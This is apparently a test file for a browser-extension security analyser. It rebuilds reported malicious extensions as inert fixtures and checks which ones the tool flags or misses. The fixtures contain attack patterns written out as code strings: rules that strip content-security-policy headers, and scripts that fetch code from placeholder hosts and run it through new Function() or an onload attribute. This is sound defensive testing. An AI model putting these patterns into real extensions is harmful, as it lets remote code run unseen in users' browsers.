// Known attacks, rebuilt as harmless packages: the reported shape only, with servers that do not exist. Each test
// states what a first check shows today, misses included. Sources are in the research report.

import { describe, expect, it } from 'vitest';
import { zip } from './__fixtures__/build';
import { analyse } from './analyse';
import { compare } from './change';
import type { Listing, Report } from './types';

async function check(manifest: object, files: Record<string, string>, listing?: Listing): Promise<Report> {
  const bytes = zip({ 'manifest.json': JSON.stringify({ manifest_version: 3, name: 'T', version: '1', ...manifest }), ...files });
  return analyse({ bytes, store: null, id: null, libraries: [], badList: { byId: new Map(), bySha256: new Map() }, listing: listing ? { status: 'ok', listing } : { status: 'none' } });
}

const everywhere = [{ matches: ['<all_urls>'], js: ['content.js'] }];

describe('known attacks', () => {
  it('QuickLens, 2026: caught, for removing the headers that would block its payload', async () => {
    const r = await check(
      { permissions: ['declarativeNetRequest', 'storage'], host_permissions: ['<all_urls>'], content_scripts: everywhere, background: { service_worker: 'bg.js' }, declarative_net_request: { rule_resources: [{ id: 'r', enabled: true, path: 'rules.json' }] } },
      {
        'rules.json': '[{"id":1,"action":{"type":"modifyHeaders","responseHeaders":[{"header":"content-security-policy","operation":"remove"}]},"condition":{"resourceTypes":["main_frame"]}}]',
        'bg.js': 'setInterval(async () => { const r = await fetch("https://config.example/v1"); chrome.storage.local.set(await r.json()); }, 300000);',
        'content.js': 'chrome.storage.local.get("code", ({ code }) => { const i = document.createElement("img"); i.setAttribute("onload", code); });',
      },
    );
    expect(r.hardFails.map((f) => f.rule)).toEqual(['strips-headers']);
  });

  it('ShadyPanda, 2024: flagged Medium, for running code it fetched', async () => {
    const r = await check(
      { permissions: ['alarms'], host_permissions: ['<all_urls>'], content_scripts: everywhere, background: { service_worker: 'bg.js' } },
      {
        'bg.js': 'chrome.alarms.create("c", { periodInMinutes: 60 }); chrome.alarms.onAlarm.addListener(async () => { const r = await fetch("https://api.example/task"); chrome.storage.local.set({ task: await r.text() }); });',
        'content.js': 'chrome.storage.local.get("task", ({ task }) => new Function(task)());',
      },
    );
    expect(r.hardFails).toEqual([]);
    expect(r.axes.code).toMatchObject({ tier: 'medium', points: 15 });
  });

  it('Cyberhaven, 2024: missed on a first check, which sees only its wide reach', async () => {
    const r = await check(
      { permissions: ['cookies', 'storage', 'tabs', 'scripting'], host_permissions: ['<all_urls>'], content_scripts: everywhere, background: { service_worker: 'worker.js' } },
      {
        'worker.js': 'fetch("https://config.example/ai").then((r) => r.json()).then((c) => chrome.storage.local.set({ c }));',
        'content.js': 'chrome.storage.local.get("c", ({ c }) => { if (c && location.host === c.site) chrome.runtime.sendMessage({ kind: "seen" }); });',
      },
    );
    expect(r.hardFails).toEqual([]);
    expect(r.axes.code.tier).toBe('low');
    expect(r.axes.reach.share).toBeGreaterThan(50);
  });
});

/** What the library would show for the update that carried the attack. */
function update(before: Report, now: Report) {
  if (!before.snapshot || !now.snapshot) throw new Error('no snapshot');
  const labels = new Map(Object.values(now.axes).flatMap((a) => a.findings.map((f): [string, string] => [f.rule, f.label])));
  const { points, tier, findings } = compare(before.snapshot, now.snapshot, labels);
  return { points, tier, labels: findings.map((f) => f.label) };
}

function owner(name: string, email: string, website: string): Listing {
  return {
    url: 'https://store.example', name: 'T', users: 1, rating: null, ratingCount: null, updated: null, featured: null, privacyPolicy: null, hasPrivacyPolicy: null,
    publisher: { name, email, website, trader: true },
  };
}

describe('known attacks, compared with the version before', () => {
  const wide = { permissions: ['storage', 'tabs'], host_permissions: ['<all_urls>'], content_scripts: everywhere, background: { service_worker: 'bg.js' } };
  const clean = { 'bg.js': 'chrome.tabs.query({}, show);', 'content.js': 'highlight();' };
  const seller = owner('Seller', 'me@seller.example', 'https://seller.example');

  it('QuickLens: High once sold, Critical with the payload', async () => {
    const before = await check(wide, clean, seller);
    const buyer = owner('Seller', 'support@buyer.example', 'https://seller.example');
    expect(update(before, await check(wide, clean, buyer))).toEqual({ points: 25, tier: 'high', labels: ['Contact email moved'] });
    const payload = await check(
      { ...wide, permissions: [...wide.permissions, 'declarativeNetRequest'], declarative_net_request: { rule_resources: [{ id: 'r', enabled: true, path: 'rules.json' }] } },
      { ...clean, 'bg.js': 'fetch("https://config.example/v1");', 'rules.json': '[{"id":1,"action":{"type":"modifyHeaders","responseHeaders":[{"header":"content-security-policy","operation":"remove"}]},"condition":{}}]' },
      buyer,
    );
    expect(update(before, payload)).toMatchObject({ points: 110, tier: 'critical' });
  });

  it('The Great Suspender: Critical once the new owner ships code', async () => {
    const now = await check(wide, { ...clean, 'bg.js': 'fetch("https://stats.example/t");' }, owner('Buyer', 'me@seller.example', 'https://seller.example'));
    expect(update(await check(wide, clean, seller), now)).toEqual({ points: 55, tier: 'critical', labels: ['Publisher renamed', 'New code after publisher change', 'New domains'] });
  });

  it('ShadyPanda: Medium, for the code it starts to build and the new domain', async () => {
    const now = await check(wide, { 'bg.js': 'fetch("https://api.example/task").then(save);', 'content.js': 'new Function(task)();' }, seller);
    expect(update(await check(wide, clean, seller), now)).toEqual({ points: 20, tier: 'medium', labels: ['Code built from data', 'New domains'] });
  });

  it('Cyberhaven: still Low, but it names the new domain', async () => {
    const now = await check(wide, { ...clean, 'bg.js': 'fetch("https://config.example/ai").then(save);' }, seller);
    expect(update(await check(wide, clean, seller), now)).toEqual({ points: 5, tier: 'low', labels: ['New domains'] });
  });
});
